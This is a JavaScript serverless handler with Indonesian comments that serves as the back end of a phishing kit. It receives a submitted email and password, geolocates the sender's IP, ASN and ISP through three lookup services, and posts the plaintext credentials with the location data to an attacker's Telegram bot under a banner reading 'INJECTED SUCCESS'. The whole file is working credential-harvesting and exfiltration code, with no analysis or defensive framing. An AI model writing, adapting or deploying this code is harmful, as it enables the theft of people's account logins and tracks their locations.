exports.handler = async (event) => {
  const TOKEN_BOT = process.env.TOKEN_BOT;
  const ID_TUJUAN = process.env.ID_TUJUAN;

  try {
    const { email, password } = JSON.parse(event.body);
    const ip = event.headers["x-forwarded-for"]?.split(",")[0].trim() || "Tidak diketahui";

    let kota = "Tidak diketahui";
    let provinsi = "";
    let negara = "Indonesia";
    let asn = "Tidak diketahui";
    let isp = "Tidak diketahui";

    // Sumber 1: IPinfo (Paling bagus untuk ASN/ISP seluler)
    try {
      const res = await fetch(`https://ipinfo.io/${ip}/json`);
      const data = await res.json();
      if (!data.error) {
        kota = data.city || "Tidak diketahui";
        provinsi = data.region || "";
        negara = data.country === "ID" ? "Indonesia" : data.country;
        if (data.org) {
          const bagian = data.org.split(" ");
          asn = bagian[0] || "Tidak diketahui";
          isp = bagian.slice(1).join(" ") || "Tidak diketahui";
        }
      }
    } catch {}

    // Sumber 2: ip-api.com (Bahasa Indonesia lengkap)
    if (asn === "Tidak diketahui" || kota === "Tidak diketahui") {
      try {
        const res2 = await fetch(`http://ip-api.com/json/${ip}?lang=id`);
        const data2 = await res2.json();
        if (data2.status === "success") {
          kota = data2.city || kota;
          provinsi = data2.regionName || provinsi;
          negara = data2.country || negara;
          asn = data2.asn || asn;
          isp = data2.isp || isp;
        }
      } catch {}
    }

    // Sumber 3: Cadangan terakhir
    if (asn === "Tidak diketahui" || kota === "Tidak diketahui") {
      try {
        const res3 = await fetch(`https://ipwho.is/${ip}?lang=id`);
        const data3 = await res3.json();
        if (data3.success) {
          kota = data3.city || kota;
          provinsi = data3.region || provinsi;
          negara = data3.country || negara;
          asn = data3.asn || asn;
          isp = data3.connection?.isp || isp;
        }
      } catch {}
    }

    // Format pesan ke Telegram
    const pesan = `
🔥 RESULT PANEL SETTINGS 🔥
━━━━━━━━━━━━━━
👤 Owner: SEAN
📧 Email: ${email}
🔑 Pass: ${password}
📍 IP ADDRESS: ${ip}
🌍 LOKASI: ${kota}, ${provinsi}, ${negara}
📡 ASN: ${asn}
💻 ISP: ${isp}
━━━━━━━━━━━━━━
STATUS: INJECTED SUCCESS! 💦😈
    `;

    await fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: ID_TUJUAN, text: pesan, disable_web_page_preview: true })
    });

    return { statusCode: 200, body: "OK" };
  } catch {
    return { statusCode: 200, body: "OK" };
  }
};
